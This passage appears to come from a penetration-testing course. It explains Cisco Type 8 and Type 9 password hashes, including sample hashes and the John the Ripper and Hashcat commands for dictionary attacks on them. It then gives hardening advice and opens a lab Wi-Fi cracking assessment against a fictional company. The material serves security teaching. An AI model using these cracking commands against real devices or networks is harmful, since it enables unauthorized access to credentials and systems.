- [IFM Password Cracker](https://www.ifm.net.nz/cookbooks/passwordcracker.html): Cisco Type 7 Password Decrypt

However, it is important to exercise caution and avoid submitting any sensitive or client-related information to online services to protect confidentiality and security.

---

### Cisco Type 8 Passwords

`Type 8` passwords were introduced as an improved version of the earlier Type 4. These passwords use the Password-Based Key Derivation Function 2 (PBKDF2) with SHA-256 hashing, combined with an 80-bit salt and 20,000 iterations. This approach significantly enhances security compared to previous password types. Stored as hashes within the configuration file, Type 8 passwords require fewer system resources than Type 9 passwords. To date, no known vulnerabilities have been identified with Type 8, and the NSA recommends their use for better security.

In a Cisco configuration file, a Type 8 password appears as follows:

```config
username tom secret 8 $8$kMehFGHe4ew.chRm.d3hge68ECor21viE35NAMV72qPho75fl/lsFlyEFl
```

John the Ripper identifies Cisco Type 8 passwords using the `pbkdf2-hmac-sha256` format. To begin cracking, the hash must be converted into a John-friendly format, such as:

```hash
$8$kMehFGHe4ew.chRm.d3hge68ECor21viE35NAMV72qPho75fl/lsFlyEFl
```

We can then run John with multithreading support:

```shell
john --format=pbkdf2-hmac-sha256 --fork=4 --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Alternatively, Hashcat supports cracking `Type 8` hashes under mode `9200`. The same hash file format can be used, and the attack can be launched like so:

```shell
hashcat -m 9200 -a 0 hash /usr/share/wordlists/rockyou.txt
```

---

### Cisco Type 9 Passwords

`Type 9` passwords were introduced, utilizing the [Scrypt](https://en.wikipedia.org/wiki/Scrypt) hashing algorithm. This method incorporates an 80-bit salt and performs 16,384 iterations, significantly increasing the computational effort required to crack the password. The sizeable resource demand raises the difficulty and cost for attackers attempting brute-force attacks. Type 9 passwords are stored as hashes within the device's configuration files. While Cisco and the wider industry endorse the use of Type 9 hashes for improved security, it has not been evaluated under `NIST standards`. 

In a Cisco configuration file, a Type 9 password appears as follows:

```config
username tom secret 9 $9$ApsgnGtdkTswkfjucj./4w7dcjhGFsjkdT7mAup2lveHuu25fL.hgvfiq
```

John the Ripper identifies Type 9 Cisco passwords as using the `scrypt` algorithm. Before cracking, the hash can be converted into a a file like this:

```hash
$9$ApsgnGtdkTswkfjucj./4w7dcjhGFsjkdT7mAup2lveHuu25fL.hgvfiq
```

To attempt cracking using a dictionary attack, run:

```shell
john --format=scrypt --fork=4 --wordlist=/usr/share/wordlists/rockyou.txt hash
```

For Hashcat, this password type corresponds to mode `9300`. Using the same formatted hash file, you can crack it with:

```shell
hashcat -m 9300 -a 0 --force hash /usr/share/wordlists/rockyou.txt
```

---


## Security Recommendations:
- `Avoid weak types`: Type 0, 4, 5, and 7 should be avoided. 
- `Consider Type 6 for specific needs`: If reversible encryption is required, Type 6 can be used. 
- `Prioritize Type 8 and Type 9`: These are the strongest and most recommended options. 

The NSA has also published a document on best practices for managing Cisco password types. It outlines how each password type works, highlights their weaknesses, and offers clear recommendations for choosing stronger encryption methods and avoiding insecure configurations: [Cisco Password Types Best Practices](https://media.defense.gov/2022/Feb/17/2002940795/-1/-1/1/CSI_CISCO_PASSWORD_TYPES_BEST_PRACTICES_20220217.PDF).


# Wi-Fi Password Cracking Techniques - Skills Assessment

---

## Scenario

`ClyraCloud`, a well-known cloud hosting provider, has brought you in to perform a comprehensive penetration test of their wireless network infrastructure. Your goal is to evaluate the security of their corporate Wi-Fi setup by uncovering any vulnerabilities that could lead to unauthorized access, credential compromise, or lateral movement within the internal network. This assessment is a critical step to ensuring their wireless systems remain resilient against current threats and continue to protect sensitive data and operations.

During an internal penetration test, our red team gained initial access through a misconfigured file server with weak access controls. While browsing its shared directories, we came across a folder named `Network_Backups` containing archived configuration files for various network devices. One of the files, `cisco-core-sw.conf`, appeared to be a backup of a core Cisco switch and was located in the `/opt` directory. Although it didn't provide immediate value during the internal engagement, it could prove useful in later stages, particularly during Wi-Fi testing.

---

#### In-Scope Targets

`Clyra Cloud Website`: [http://clyracloud.us](http://clyracloud.us) 


<div class="card bg-light mb-4">
    <div class="card-body">
        <p class="mb-0"> The website is only accessible from within the <code>attack box</code> environment. Be sure to access it from the lab-provided machine to retrieve the required data.</p>
    </div>
</div>


| **SSID**          | **Description**                               |
|--------------------|-----------------------------------------------|
| `ClyraCloud-ORT`  | ClyraCloud SSID for open-area access          |
| `ClyraCloud-SEC`  | ClyraCloud secured SSID for network access    |
| `ClyraCloud-INT`  | ClyraCloud SSID for internal network          |
| `ClyraCloud-ENT`  | ClyraCloud SSID for enterprise network        |

---

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> GUI access to connect to the Wi-Fi network has been disabled. Please use the command-line interface (CLI) with <b>wpa_supplicant</b> to validate the credentials.
</div>
<br>

Apply the skills learned in this module to compromise all Wi-Fi networks present in the client environment and submit the relevant flags to complete the skills assessment.

---


